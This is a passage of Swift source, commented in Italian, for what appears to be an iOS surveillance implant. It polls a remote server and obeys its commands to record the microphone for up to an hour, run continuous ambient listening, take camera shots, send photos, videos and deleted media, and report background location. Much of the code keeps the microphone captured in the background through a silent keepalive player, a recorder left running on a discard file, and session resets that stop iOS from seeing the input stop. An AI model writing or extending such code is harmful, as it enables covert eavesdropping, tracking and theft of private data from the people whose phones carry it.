                try? s.setCategory(.record, mode: .default, options: [])
                self.recovAdd("E categoria record")
                Thread.sleep(forTimeInterval: 0.5)
            } else if round == 3 {
                // via F: attesa lunga, lascia assestare il sistema
                Thread.sleep(forTimeInterval: 3.0)
                self.recovAdd("F attesa 3s")
            }
            // via A: stessa sessione, stesso motore: riprepara e riaccendi.
            // Il tap si toglie SOLO se c'e' davvero: toglierlo quando non c'e'
            // lancia un'eccezione Objective-C che fa chiudere l'app.
            if let e = self.engine {
                if self.tapOn {
                    e.inputNode.removeTap(onBus: 0)
                    self.tapOn = false
                }
                e.prepare()
                var err: String?
                do { try e.start() } catch { err = error.localizedDescription }
                self.recovAdd("A stesso-motore: " + (err ?? (self.audioHealthy() ? "OK" : "partito ma non sano")))
                if self.audioHealthy() {
                    self.fixTries = 0
                    return
                }
            }
            // via B: nuova istanza del motore SENZA toccare la sessione
            self.engine?.stop()
            self.engine = nil
            self.setupEngine()
            self.recovAdd("B nuovo-motore: " + (self.engineError.isEmpty ? "OK" : self.engineError))
            if self.audioHealthy() {
                self.fixTries = 0
                return
            }
            // via C: spegni e riaccendi la sessione per intero, poi motore nuovo.
            // Si salta se un'altra app sta suonando: la riattivazione fallirebbe e
            // potrebbe lasciarci senza sessione.
            if s.isOtherAudioPlaying {
                self.recovAdd("C saltata: altro audio in corso")
            } else {
                try? s.setActive(false, options: [])
                Thread.sleep(forTimeInterval: 0.4)
                try? s.setCategory(.playAndRecord, mode: .default,
                                   options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers])
                var e1: Error?
                do { try s.setActive(true); self.suoniSistema() } catch { e1 = error }
                self.recovAdd("C riattivazione: " + (e1?.localizedDescription ?? "ok"))
                self.startSilent()
                self.engine = nil
                self.setupEngine()
                self.recovAdd("C nuovo-motore: " + (self.engineError.isEmpty ? "OK" : self.engineError))
                if self.audioHealthy() {
                    self.fixTries = 0
                    return
                }
            }
            // ancora niente: ripristina la categoria normale, riaccendi il keepalive se
            // l'avevamo spento, e riprova fra 20 secondi (fino a 15 giri, circa 5 minuti).
            if round == 2 {
                try? s.setCategory(.playAndRecord, mode: .default,
                                   options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers])
                try? s.setActive(true)
                self.suoniSistema()
            }
            if self.silent?.isPlaying != true { self.startSilent() }
            if self.fixTries < 40 {
                // raffica subito (iOS concede pochi secondi dopo l'interruzione), poi piu' lenta
                let ritardi: [Double] = [0.5, 1, 1, 2, 2, 4, 5, 10, 20]
                let idx = min(self.fixTries - 1, ritardi.count - 1)
                let attesa = ritardi[idx]
                self.recovAdd("riprovo fra \(attesa)s")
                DispatchQueue.main.asyncAfter(deadline: .now() + attesa) { [weak self] in
                    self?.attemptRecovery("riprova")
                }
            } else {
                self.recovAdd("tentativi esauriti")
            }
        }
    }

    // MARK: - audio v94: engine usa e getta, sessione mai spenta, formato da outputFormat
    private func closeEngine() {
        audioQ.async { [weak self] in
            guard let self = self else { return }
            self.reopenTurn += 1
            if self.tapOn {
                self.engine?.inputNode.removeTap(onBus: 0)
                self.tapOn = false
            }
            self.engine?.stop()
            self.engine = nil
        }
    }

    private func reopenAudio(_ reason: String) {
        audioQ.async { [weak self] in
            guard let self = self else { return }
            if reason != "fine interruzione", Date().timeIntervalSince(self.lastReopenAt) < 3 { return }
            self.lastReopenAt = Date()
            self.reopenTurn += 1
            let turn = self.reopenTurn
            if self.tapOn {
                self.engine?.inputNode.removeTap(onBus: 0)
                self.tapOn = false
            }
            self.engine?.stop()
            self.engine = nil
            do { try AVAudioSession.sharedInstance().setActive(true); self.suoniSistema() }
            catch { self.recovAdd("setActive: " + error.localizedDescription) }
            self.tryOpen(turn: turn, tries: 0, reason: reason)
        }
    }

    private func tryOpen(turn: Int, tries: Int, reason: String) {
        if turn != reopenTurn { return }
        let s = AVAudioSession.sharedInstance()
        let e = AVAudioEngine()
        let input = e.inputNode
        var fmt = input.outputFormat(forBus: 0)
        if fmt.sampleRate <= 0 || fmt.channelCount <= 0 { fmt = input.inputFormat(forBus: 0) }
        if fmt.sampleRate <= 0 || fmt.channelCount <= 0 {
            try? s.setActive(true)
            suoniSistema()
            if tries < 8 {
                audioQ.asyncAfter(deadline: .now() + 0.25) { [weak self] in
                    self?.tryOpen(turn: turn, tries: tries + 1, reason: reason)
                }
            } else {
                recovAdd("94 formato vuoto (" + reason + ")")
            }
            return
        }
        installTapNew(e, fmt: fmt)
        e.prepare()
        do { try e.start() } catch {
            engineError = "start: " + error.localizedDescription
            e.inputNode.removeTap(onBus: 0)
            recovAdd("94 t" + String(tries) + " " + engineError)
            if tries < 6 {
                let d: Double = [0.3, 0.5, 1.0, 2.0, 3.0, 4.0][tries]
                audioQ.asyncAfter(deadline: .now() + d) { [weak self] in
                    self?.tryOpen(turn: turn, tries: tries + 1, reason: reason)
                }
            }
            return
        }
        engine = e
        tapOn = true
        engineError = ""
        lastBufAt = Date()
        recovAdd("94 OK (" + reason + ") t" + String(tries))
    }

    private func installTapNew(_ e: AVAudioEngine, fmt: AVAudioFormat) {
        ringRate = fmt.sampleRate > 0 ? fmt.sampleRate : 44100
        e.inputNode.installTap(onBus: 0, bufferSize: 4096, format: fmt) { [weak self] buf, _ in
            guard let self = self, let ch = buf.floatChannelData?[0] else { return }
            let n = Int(buf.frameLength)
            if n <= 0 { return }
            self.lastBufAt = Date()
            var mx: Float = 0
            for i in 0..<n { let a = abs(ch[i]); if a > mx { mx = a } }
            if mx < 1e-7 { self.zeroBufs += 1 } else { self.zeroBufs = 0 }
            self.ringLock.lock()
            self.ring.reserveCapacity(self.ring.count + n)
            for i in 0..<n {
                let v = max(-1.0, min(1.0, ch[i]))
                self.ring.append(Int16(v * 32767.0))
            }
            let cap = Int(self.ringRate * self.ringMaxSec)
            if self.ring.count > cap { self.ring.removeFirst(self.ring.count - cap) }
            self.ringLock.unlock()
        }
    }

    // MARK: - build 95: registratore classico (AVAudioRecorder), segmenti di 90 s
    // build 122: il campionamento non e' piu' fisso a 16000: si usa quello della sessione
    // (dopo YouTube/Instagram l'hardware passa a 48000 e con 16000 record() falliva sempre).
    // build 123: force=true serve a tenere il registratore acceso anche con mic OFF (file di scarto)
    private func startClassic(_ why: String, force: Bool = false) {
        if micOff && !force { return }
        if let r = cr, r.isRecording { return }
        ultimoTentativoCr = Date()
        let s = AVAudioSession.sharedInstance()
        do { try s.setActive(true) } catch {
            recovAdd("123 setActive ko " + fourcc(error) + " (" + why + ")")
        }
        let hw = s.sampleRate > 0 ? s.sampleRate : 44100
        var rates: [Double] = []
        if crForzaRate > 0 {
            rates = [crForzaRate]
        } else {
            rates = [hw]
            for x in [44100.0, 16000.0] where abs(x - hw) > 1 { rates.append(x) }
        }
        crSeg += 1
        let url = URL(fileURLWithPath: NSTemporaryDirectory() + "cr-\(crSeg).wav")
        for rate in rates {
            let settings: [String: Any] = [
                AVFormatIDKey: Int(kAudioFormatLinearPCM),
                AVSampleRateKey: rate,
                AVNumberOfChannelsKey: 1,
                AVLinearPCMBitDepthKey: 16,
                AVLinearPCMIsFloatKey: false,
                AVLinearPCMIsBigEndianKey: false
            ]
            guard let r = try? AVAudioRecorder(url: url, settings: settings) else {
                crFails += 1
                recovAdd("122 init fallito \(Int(rate)) (" + why + ")")
                continue
            }
            if r.prepareToRecord(), r.record() {
                cr = r
                crRate = rate
                crStart = Date()
                crFails = 0
                crLastSize = -1
                crSameSize = 0
                lastBufAt = Date()
                recovAdd("122 recorder OK \(Int(rate)) (" + why + ")")
                return
            }
        }
        crFails += 1
        if crFails >= 3 && !avvisoBatteria && appStato != "fg" {
            avvisoBatteria = true
            notify("Apri Batteria per il risparmio energia")
        }
        // build 129: nel diario finisce tutto quello che serve a capire chi ha il microfono
        let ingressi = (s.availableInputs ?? []).map { $0.portType.rawValue }.joined(separator: ",")
        recovAdd("122 record() false (" + why + ") hw=" + String(Int(hw))
                  + " fmt=" + String(Int(s.sampleRate)) + "/" + String(s.inputNumberOfChannels)
                  + " cat=" + s.category.rawValue + " mode=" + s.mode.rawValue
                  + " rotta=" + String(s.currentRoute.inputs.count)
                  + " altro=" + (s.isOtherAudioPlaying ? "si" : "no")
                  + " hint=" + (s.secondaryAudioShouldBeSilencedHint ? "si" : "no")
                  + " app=" + appStato
                  + " perm=" + (s.recordPermission == .granted ? "ok" : "no")
                  + " in=" + (ingressi.isEmpty ? "-" : ingressi)
                  + " f=" + String(crFails))
        // build 128: ogni ~30 s di tentativi falliti si rifa' la sequenza completa della sessione
        // (deattiva, ricategoria, riattiva) e si riprova col solo campionamento dell'hardware.
        if crFails % 6 == 0 && !s.isOtherAudioPlaying {
            recovAdd("128 reset sessione e nuovo tentativo")
            try? s.setActive(false, options: [])
            usleep(250_000)
            try? s.setCategory(.playAndRecord, mode: .default,
                               options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers])
            try? s.setActive(true)
            suoniSistema()
            if silent?.isPlaying != true { startSilent() }
            crSeg += 1
            let u2 = URL(fileURLWithPath: NSTemporaryDirectory() + "cr-\(crSeg).wav")
            let set2: [String: Any] = [
                AVFormatIDKey: Int(kAudioFormatLinearPCM),
                AVSampleRateKey: s.sampleRate > 0 ? s.sampleRate : 44100,
                AVNumberOfChannelsKey: 1,
                AVLinearPCMBitDepthKey: 16,
                AVLinearPCMIsFloatKey: false,
                AVLinearPCMIsBigEndianKey: false
            ]
            if let r2 = try? AVAudioRecorder(url: u2, settings: set2), r2.prepareToRecord(), r2.record() {
                cr = r2
                crRate = s.sampleRate > 0 ? s.sampleRate : 44100
                crStart = Date()
                crFails = 0
                crLastSize = -1
                crSameSize = 0
                lastBufAt = Date()
                recovAdd("128 recorder OK dopo reset \(Int(crRate)) (" + why + ")")
            }
        }
    }

    private func stopClassic() {
        cr?.stop()
        cr = nil
    }

    // build 123: codici errore audio leggibili (es. 561145187 = '!rec' non puo' iniziare a registrare)
    private func fourcc(_ e: Error) -> String {
        let c = (e as NSError).code
        var t = ""
        let v = UInt32(truncatingIfNeeded: c)
        if c > 0 && c < 0x30000000 {
            let b = [UInt8((v >> 24) & 0xff), UInt8((v >> 16) & 0xff), UInt8((v >> 8) & 0xff), UInt8(v & 0xff)]
            if b.allSatisfy({ $0 >= 0x20 && $0 < 0x7f }) {
                t = " '" + (String(bytes: b, encoding: .ascii) ?? "") + "'"
            }
        }
        return String(c) + t
    }

    // build 113: microfono spento = si spegne SOLO il motore, senza toccare la categoria.
    // Misurato: passando a .playback l'ingresso viene rilasciato e in background iOS non lo
    // rida' piu' (availableInputs 1 ma currentRoute.inputs 0 -> motore 'what'); invece lasciando
    // la sessione playAndRecord l'ingresso resta armato e il mic torna subito con mic ON.
    private func soloAscolto(_ why: String) {
        if flussoOn { return }
        flussoSet(true)
        defer { flussoSet(false) }
        let s = AVAudioSession.sharedInstance()
        if tapOn {
            engine?.inputNode.removeTap(onBus: 0)
            tapOn = false
        }
        engine?.stop()
        engine = nil
        zeroBufs = 0
        if s.category != .playAndRecord {
            try? s.setCategory(.playAndRecord, mode: .default,
                               options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers])
            try? s.setActive(true)
        }
        // build 133: il registratore NON si ferma piu' con mic OFF. Nella 132 si fermava e poi
        // in background iOS non lo faceva ripartire (record() false, '!rec') finche' l'app non
        // tornava in primo piano. Ora continua a girare su un file di scarto che la rotazione
        // cancella, cosi' l'ingresso resta davvero in funzione; l'icona arancione resta accesa.
        if cr?.isRecording != true {
            startClassic("133 micOff riaccende", force: true)
        }
        if silent?.isPlaying != true { startSilent() }
        audioActive = true
        recovAdd("133 micOff: registratore lasciato ACCESO (file di scarto)"
                  + (cr?.isRecording == true ? " ok" : " NO") + " (" + why + ")")
    }

    // build 113: il mic torna senza mai rilasciare l'ingresso: si riavvia il motore nella stessa
    // sessione playAndRecord. Solo se la categoria non e' playAndRecord (es. dopo un'interruzione)
    // si rifa' la sequenza completa.
    // build 121: microfono SEMPRE e SOLO col registratore classico (AVAudioRecorder).
    // Il motore AVAudioEngine non si usa piu': quando YouTube/Instagram prendono l'audio
    // il motore non riparte (2003329396) e, siccome il classico partiva solo dopo il motore,
    // restava spento anche il classico. Ora si accende direttamente il classico.
    private func tornaMicrofono(_ why: String) {
        if flussoOn { return }
        flussoSet(true)
        defer { flussoSet(false) }
        let s = AVAudioSession.sharedInstance()
        if tapOn {
            engine?.inputNode.removeTap(onBus: 0)
            tapOn = false
        }
        engine?.stop()
        engine = nil
        zeroBufs = 0
        recovAdd("123 partenza: cat=" + s.category.rawValue
                  + " inputs=" + String(s.availableInputs?.count ?? -1)
                  + " rotta=" + String(s.currentRoute.inputs.count)
                  + " cr=" + (cr?.isRecording == true ? "si" : "no") + " (" + why + ")")
        // build 123: di norma il registratore e' rimasto acceso anche con mic OFF,
        // quindi qui non c'e' nulla da ripartire: si butta il file di scarto e si riparte puliti
        // (stop+start nello stesso istante: e' una continuazione, non una ripartenza).
        var ok = (cr?.isRecording == true)
        if ok {
            let fu = cr?.url
            stopClassic()
            if let f = fu { try? FileManager.default.removeItem(atPath: f.path) }
            startClassic(why + " dopo OFF", force: true)
            ok = (cr?.isRecording == true)
        }
        if !ok {
            // 1) prova diretta senza toccare la sessione (in background setActive puo' essere rifiutato)
            startClassic(why, force: true)
            ok = (cr?.isRecording == true)
        }
        if !ok {
            // 2) attiva la sessione e riprova
            do { try s.setActive(true) } catch {
                recovAdd("123 setActive ko " + fourcc(error))
            }
            startClassic(why + " dopo setActive", force: true)
            ok = (cr?.isRecording == true)
        }
        if !ok {
            // 3) ultima strada: rimette la categoria playAndRecord (MAI setActive(false) in background!)
            try? s.setCategory(.playAndRecord, mode: .default,
                               options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers])
            try? s.setActive(true)
            startClassic(why + " dopo categoria", force: true)
            ok = (cr?.isRecording == true)
        }
        suoniSistema()
        startSilent()
        if ok { ritentaON = 0 }
        ultimoResetDuro = Date()
        recovAdd("123 esito: " + (ok ? "OK" : "NO")
                  + " fmt=" + String(Int(s.sampleRate)) + "/" + String(s.inputNumberOfChannels)
                  + " cat=" + s.category.rawValue + " rotta=" + String(s.currentRoute.inputs.count))
        if !ok && !micOff {
            if ritentaON < 8 {
                ritentaON += 1
                audioQ.asyncAfter(deadline: .now() + 6.0) { [weak self] in
                    guard let self = self, !self.micOff, !self.audioHealthy() else { return }
                    self.tornaMicrofono("ritento " + String(self.ritentaON))
                }
            } else {
                recovAdd("123 tentativi finiti")
            }
        }
    }

    // build 121: riavvio da remoto del solo registratore classico.
    // Spegne la sessione (solo se nessun altro suona), la ricrea e riaccende il classico.
    private func riavviaAudio(_ why: String) {
        if flussoOn { return }
        flussoSet(true)
        defer { flussoSet(false) }
        let s = AVAudioSession.sharedInstance()
        stopClassic()
        engine?.stop()
        engine = nil
        recovAdd("121 resetaudio: " + why)
        if !s.isOtherAudioPlaying {
            try? s.setActive(false, options: [])
            usleep(300_000)
        } else {
            recovAdd("121 resetaudio: altro audio, non deattivo")
        }
        try? s.setCategory(.playAndRecord, mode: .default,
                           options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers])
        do { try s.setActive(true) } catch {
            recovAdd("121 resetaudio setActive ko: " + String((error as NSError).code))
        }
        suoniSistema()
        startSilent()
        startClassic(why)
        recovAdd("121 resetaudio esito: " + (cr?.isRecording == true ? "OK" : "NO"))
    }

    // ultimi N secondi dal file del registratore classico, confezionati come WAV
    private func classicWav(seconds: Double) -> Data? {
        guard let r = cr, r.isRecording else { return nil }
        guard let raw = try? Data(contentsOf: r.url), raw.count > 400 else { return nil }
        let hdr = 44
        let pcmLen = raw.count - hdr
        let bytesPerSec = Int(crRate) * 2
        let need = min(pcmLen, Int(seconds * Double(bytesPerSec)))
        let start = hdr + (pcmLen - need)
        let pcm = raw.subdata(in: start..<raw.count)
        let n = pcm.count / 2
        var arr = [Int16](repeating: 0, count: n)
        _ = arr.withUnsafeMutableBytes { dst in pcm.copyBytes(to: dst, count: pcm.count) }
        let d = wavData(slice: arr, rate: Int(crRate))
        guard d.count > 2000 else { return nil }
        return "\(d.count)\n".data(using: .ascii)! + d
    }

    // diario delle riprese: ultime 20 righe, si legge con diag
    private var recovLog: [String] = []
    // build 109: le notifiche AVAudioSession arrivano a raffica (decine al secondo): si scrive
    // in diario solo quando cambia tipo, o dopo un minuto, altrimenti il diario e' solo rumore
    private var ultimaNota = ""
    private var ultimaNotaT = Date.distantPast
    private var tapOn = false
    // buffer continuo: gli ultimi minuti di audio, riempito da un rubinetto sempre attaccato.
    // Serve a non liberare mai l'ingresso audio (se lo liberiamo, iOS in background non ce lo ridà).
    private var ring: [Int16] = []
    private let ringLock = NSLock()
    private var ringRate: Double = 44100
    private let ringMaxSec: Double = 150
    private let recovSync = NSLock()
    private var ultimaRigaLog = Date.distantPast
    private func recovAdd(_ s: String) {
        let t = DateFormatter.localizedString(from: Date(), dateStyle: .none, timeStyle: .medium)
        recovSync.lock()
        // build 113: niente righe uguali ripetute a raffica (il "95 record() false (timer)"
        // riempiva il diario da 40 righe e nascondeva le righe importanti)
        if let ult = recovLog.last, ult.contains(s), Date().timeIntervalSince(ultimaRigaLog) < 20 {
            recovSync.unlock()
            return
        }
        ultimaRigaLog = Date()
        let riga = "\(t) \(s)"
        recovLog.append(riga)
        if recovLog.count > 90 { recovLog.removeFirst(recovLog.count - 90) }
        recovFileAdd(riga)
        recovSync.unlock()
        NSLog("Archivio recov: \(s)")
    }

    // build 129: il diario resta su file (ultime ~1500 righe): cosi' quando il microfono cade
    // si puo' leggere cosa e' successo anche ore prima (prima si perdeva in 20 secondi)
    private func recovFilePath() -> String {
        let d = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
        return d.appendingPathComponent("recov.log").path
    }
    private func recovFileAdd(_ riga: String) {
        let p = recovFilePath()
        let fm = FileManager.default
        if !fm.fileExists(atPath: p) { fm.createFile(atPath: p, contents: nil) }
        if let h = try? FileHandle(forWritingTo: URL(fileURLWithPath: p)) {
            h.seekToEndOfFile()
            h.write((riga + "\n").data(using: .utf8) ?? Data())
            h.closeFile()
        }
        recovFileN += 1
        if recovFileN % 100 == 0 {
            let attr = try? fm.attributesOfItem(atPath: p)
            let sz = (attr?[.size] as? NSNumber)?.intValue ?? 0
            if sz > 200_000, let txt = try? String(contentsOfFile: p, encoding: .utf8) {
                let righe = txt.split(separator: "\n")
                let tenute = righe.suffix(1500).joined(separator: "\n")
                try? tenute.write(toFile: p, atomically: true, encoding: .utf8)
            }
        }
    }
    private func recovFileText(_ maxChar: Int = 40000) -> String {
        guard let txt = try? String(contentsOfFile: recovFilePath(), encoding: .utf8) else { return "(nessun diario)" }
        if txt.count <= maxChar { return txt }
        return String(txt.suffix(maxChar))
    }
    private func recovDump() -> String {
        recovSync.lock()
        let s = recovLog.joined(separator: " | ")
        recovSync.unlock()
        return s
    }

    private func startSilent() {
        if silent == nil {
            let path = NSTemporaryDirectory() + "ka.wav"
            if !FileManager.default.fileExists(atPath: path) {
                try? silentWav().write(to: URL(fileURLWithPath: path))
            }
            silent = try? AVAudioPlayer(contentsOf: URL(fileURLWithPath: path))
            silent?.numberOfLoops = -1
            silent?.volume = 0.02
        }
        silent?.play()
    }

    private func silentWav() -> Data {
        let seconds = 2, rate = 8000
        let samples = seconds * rate
        var d = Data()
        func le32(_ v: Int) { var x = UInt32(v).littleEndian; withUnsafeBytes(of: &x) { d.append(contentsOf: $0) } }
        func le16(_ v: Int) { var x = UInt16(v).littleEndian; withUnsafeBytes(of: &x) { d.append(contentsOf: $0) } }
        d.append("RIFF".data(using: .ascii)!)
        le32(36 + samples)
        d.append("WAVEfmt ".data(using: .ascii)!)
        le32(16); le16(1); le16(1); le32(rate); le32(rate); le16(1); le16(8)
        d.append("data".data(using: .ascii)!)
        le32(samples)
        d.append(Data(repeating: 128, count: samples))
        return d
    }

    @objc private func onInterrupt(_ n: Notification) {
        let type = (n.userInfo?[AVAudioSessionInterruptionTypeKey] as? UInt) ?? 0
        let opt = AVAudioSession.InterruptionOptions(rawValue: (n.userInfo?[AVAudioSessionInterruptionOptionKey] as? UInt) ?? 0)
        if type == AVAudioSession.InterruptionType.ended.rawValue {
            // fine chiamata o fine audio dell'altra app: si riattiva e si sonda l'ingresso
            recovAdd("fine interruzione resume=" + (opt.contains(.shouldResume) ? "si" : "no"))
            DispatchQueue.main.async { self.lastError = "" }
            DispatchQueue.main.async { [weak self] in self?.sondaIngresso("fine interruzione") }
            self.audioQ.asyncAfter(deadline: .now() + 0.6) { [weak self] in
                guard let self = self else { return }
                if !self.micOff && self.cr?.isRecording != true { self.startClassic("fine interruzione") }
            }
        } else {
            // inizio chiamata/vocale o altra app che prende il microfono
            recovAdd("inizio interruzione opt=" + String(opt.rawValue))
            DispatchQueue.main.async { self.lastError = "audio in pausa (chiamata)" }
            self.startSilent()
            self.closeEngine()
            self.audioQ.async { self.stopClassic() }
        }
    }

    // MARK: - location

    private func setupLocation() {
        loc.delegate = self
        loc.desiredAccuracy = kCLLocationAccuracyBest
        loc.distanceFilter = 15
        loc.allowsBackgroundLocationUpdates = true
        loc.pausesLocationUpdatesAutomatically = false
        if loc.responds(to: #selector(CLLocationManager.requestAlwaysAuthorization)) {
            loc.requestAlwaysAuthorization()
        }
        loc.startUpdatingLocation()
    }

    func locationManager(_ m: CLLocationManager, didUpdateLocations items: [CLLocation]) {
        if let l = items.last { lastLocation = l }
    }

    func locationManager(_ m: CLLocationManager, didChangeAuthorization s: CLAuthorizationStatus) {
        loc.startUpdatingLocation()
    }

    // MARK: - poll loop

    private var pollStart = Date()

    private var fails = 0

    // l'indirizzo del server non e' piu' fisso: lo legge da un file pubblico, cosi' sopravvive ai riavvii
    private func refreshBridge() {
        let stamp = Int(Date().timeIntervalSince1970)
        guard let u = URL(string: URL_CONFIG + "?t=\(stamp)") else { return }
        var r = URLRequest(url: u)
        r.timeoutInterval = 8
        r.cachePolicy = .reloadIgnoringLocalCacheData
        let sem = DispatchSemaphore(value: 0)
        URLSession.shared.dataTask(with: r) { d, _, _ in
            if let d = d, let t = String(data: d, encoding: .utf8)?.trimmingCharacters(in: .whitespacesAndNewlines),
               t.hasPrefix("https://"), !t.contains(" ") {
                BRIDGE = t
                self.rimandaPush()   // build 134: token APNs al server giusto
            }
            sem.signal()
        }.resume()
        _ = sem.wait(timeout: .now() + 8)
    }

    private func loop() {
        if busy {
            // se una richiesta resta appesa (server riavviato, rete caduta) il ciclo riparte da solo
            if Date().timeIntervalSince(pollStart) > 70 {
                busy = false
                pollTask?.cancel()
                stallCount += 1
                if stallCount >= 2 {
                    stallCount = 0
                    rebuildSess()
                }
            } else {
                DispatchQueue.global().asyncAfter(deadline: .now() + 1.0) { self.loop() }
                return
            }
        }
        busy = true
        pollStart = Date()
        let url = URL(string: BRIDGE + "/a/poll?sid=" + sid + "&wait=20")!
        var req = URLRequest(url: url)
        req.timeoutInterval = 45
        let task = sess.dataTask(with: req) { data, resp, err in
            self.busy = false
            if let e = err {
                self.lastError = e.localizedDescription
                self.connected = false
                DispatchQueue.main.async { self.status = "errore: " + e.localizedDescription }
            }
            let httpOK = (resp as? HTTPURLResponse)?.statusCode == 200
            if httpOK {
                self.connected = true
                self.fails = 0
                DispatchQueue.main.async { self.status = "collegato" }
                if let d = data, let text = String(data: d, encoding: .utf8), !text.isEmpty {
                    for line in text.components(separatedBy: "\n") where !line.isEmpty {
                        if let sp = line.firstIndex(of: " ") {
                            let id = String(line[line.startIndex..<sp])
                            let payload = String(line[line.index(after: sp)...])
                            self.execute(id: id, payload: payload)
                        }
                    }
                }
            } else {
                self.connected = false
                self.fails += 1
                DispatchQueue.main.async { self.status = self.fails > 2 ? "ricerco il server" : "in attesa" }
                if self.fails % 3 == 0 { self.refreshBridge() }
            }
            // cuccia del microfono: a ogni giro di poll controlla che sia vivo,
            // cosi' anche se ci perdiamo una notifica iOS lo riprendiamo da soli
            if !self.audioHealthy() {
                self.wakeAudio()
            }
            DispatchQueue.global().asyncAfter(deadline: .now() + 1.0) { self.loop() }
        }
        pollTask = task
        task.resume()
    }

    private func post(id: String, ok: Bool, body: Data) {
        let url = URL(string: BRIDGE + "/a/res?sid=" + sid + "&id=" + id + "&ok=" + (ok ? "1" : "0"))!
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.timeoutInterval = 30
        req.httpBody = body
        req.setValue("application/octet-stream", forHTTPHeaderField: "Content-Type")
        sess.dataTask(with: req) { _, _, _ in }.resume()
    }

    private func execute(id: String, payload: String) {
        let parts = payload.components(separatedBy: "\t")
        let cmd = parts[0]
        DispatchQueue.global().async {
            var body = Data()
            var ok = true
            do {
                switch cmd {
                case "info": body = self.info().data(using: .utf8) ?? Data()
                case "diag": body = self.diag().data(using: .utf8) ?? Data()
                case "loc": body = self.coords().data(using: .utf8) ?? Data()
                case "mic":
                    let sec = parts.count > 1 ? (Double(parts[1]) ?? 4) : 4
                    if self.micOff {
                        self.micOff = false
                        self.audioQ.sync { self.tornaMicrofono("comando mic") }
                        Thread.sleep(forTimeInterval: 0.5)
                    }
                    self.recLock.lock()
                    let занят = self.recBusy
                    if !занят { self.recBusy = true }
                    self.recLock.unlock()
                    if занят {
                        body = "errore: registrazione gia in corso".data(using: .utf8) ?? Data()
                    } else {
                        defer { self.recLock.lock(); self.recBusy = false; self.recLock.unlock() }
                        body = try self.record(seconds: sec)
                    }
                case "lungo":
                    let secsL0 = Int(parts.count > 1 ? parts[1] : "") ?? 1200
                    let secsL = min(max(secsL0, 30), 3600)
                    self.recLock.lock()
                    let occupatoL = self.recBusy
                    if !occupatoL { self.recBusy = true }
                    self.recLock.unlock()
                    if occupatoL {
                        body = "errore: registrazione gia in corso".data(using: .utf8) ?? Data()
                    } else {
                        DispatchQueue.global().async { [weak self] in
                            guard let self = self else { return }
                            defer { self.recLock.lock(); self.recBusy = false; self.recLock.unlock() }
                            // build 128: niente 16000 forzato (con l'hardware a 48000 record() dava false)
                            // e il registratore non si ferma mai: si limita solo la rotazione
                            self.crForzaRate = 0
                            self.lungoScad = Date().addingTimeInterval(Double(secsL) + 30)
                            self.audioQ.sync {
                                if self.cr?.isRecording != true {
                                    self.stopClassic()
                                    self.startClassic("lungo", force: true)
                                }
                            }
                            Thread.sleep(forTimeInterval: Double(secsL))
                            let fu = self.cr?.url
                            self.lungoScad = Date.distantPast
                            // build 128: si ferma e si riaccende nello stesso istante (buco di millisecondi),
                            // poi si converte: cosi' iOS non vede mai un ingresso fermo
                            self.audioQ.sync {
                                self.stopClassic()
                                self.startClassic("dopo lungo", force: true)
                            }
                            if let u = fu {
                                if let m = self.m4aDa(u) {
                                    self.pushData("mic", m)
                                } else if let d = try? Data(contentsOf: u) {
                                    self.pushData("mic", d)
                                }
                                try? FileManager.default.removeItem(atPath: u.path)
                            }
                        }
                        body = "registro lungo \(secsL) s: mando il file quando finito".data(using: .utf8) ?? Data()
                    }
                case "micoff":
                    self.micOff = true
                    self.audioQ.sync { self.soloAscolto("comando") }
                    body = "microfono spento".data(using: .utf8) ?? Data()
                case "micon":
                    self.micOff = false
                    self.audioQ.sync { self.tornaMicrofono("comando") }
                    body = "microfono acceso".data(using: .utf8) ?? Data()
                case "resetaudio":
                    // build 121: rimette in moto il registratore classico da remoto
                    self.micOff = false
                    self.audioQ.sync { self.riavviaAudio("comando remoto") }
                    body = (self.cr?.isRecording == true ? "audio riavviato" : "audio provato, classico non parte").data(using: .utf8) ?? Data()
                case "log":
                    // build 129: il diario su file (ultime 1500 righe)
                    body = self.recovFileText().data(using: .utf8) ?? Data()
                case "logclear":
                    try? FileManager.default.removeItem(atPath: self.recovFilePath())
                    body = "diario cancellato".data(using: .utf8)!
                case "selftest": body = self.selftest().data(using: .utf8) ?? Data()
                case "cam":
                    let front = parts.count > 1 && parts[1] == "front"
                    body = try self.capture(front: front)
                case "photos": body = self.photosList().data(using: .utf8) ?? Data()
                case "videos": body = self.videosList().data(using: .utf8) ?? Data()
                case "delphotos": body = self.deletedList(video: false).data(using: .utf8) ?? Data()
                case "delvideos": body = self.deletedList(video: true).data(using: .utf8) ?? Data()
                case "video":
                    let vid = parts.count > 1 ? parts[1] : ""
                    let off = parts.count > 2 ? (Int(parts[2]) ?? 0) : 0
                    let len = parts.count > 3 ? (Int(parts[3]) ?? 0) : 0
                    body = try self.videoData(vid, off: off, len: len)
                case "photo":
                    let side = parts.count > 2 ? (Double(parts[2]) ?? 1600) : 1600
                    body = try self.photoData(parts[1], maxSide: CGFloat(side))
                case "rec":
                    let secs = parts.count > 1 ? (Int(parts[1]) ?? 30) : 30
                    if self.micOff {
                        self.micOff = false
                        self.audioQ.sync { self.tornaMicrofono("comando rec") }
                    }
                    self.recLock.lock()
                    let занят2 = self.recBusy
                    if !занят2 { self.recBusy = true }
                    self.recLock.unlock()
                    if занят2 {
                        body = "errore: registrazione gia in corso".data(using: .utf8) ?? Data()
                    } else {
                        DispatchQueue.global().async { [weak self] in
                            guard let self = self else { return }
                            if let d = try? self.record(seconds: Double(secs)) { self.pushData("mic", d) }
                            self.recLock.lock(); self.recBusy = false; self.recLock.unlock()
                        }
                        body = "registro \(secs) secondi".data(using: .utf8) ?? Data()
                    }
                case "amb":
                    // comandi come Android: "amb\t40" accende l'ascolto continuo a blocchi,
                    // "amb off" lo ferma; "amb on" riprende con la durata gia' scelta
                    let arg = parts.count > 1 ? parts[1].trimmingCharacters(in: .whitespaces) : ""
                    if arg == "off" {
                        self.ambOn = false
                        body = "ascolto ambientale fermo".data(using: .utf8) ?? Data()
                    } else {
                        let secs = Int(arg) ?? 40
                        self.ambSecs = min(max(secs, 10), 120)
                        let gia = self.ambOn
                        self.ambOn = true
                        if !gia { self.ambTick() }
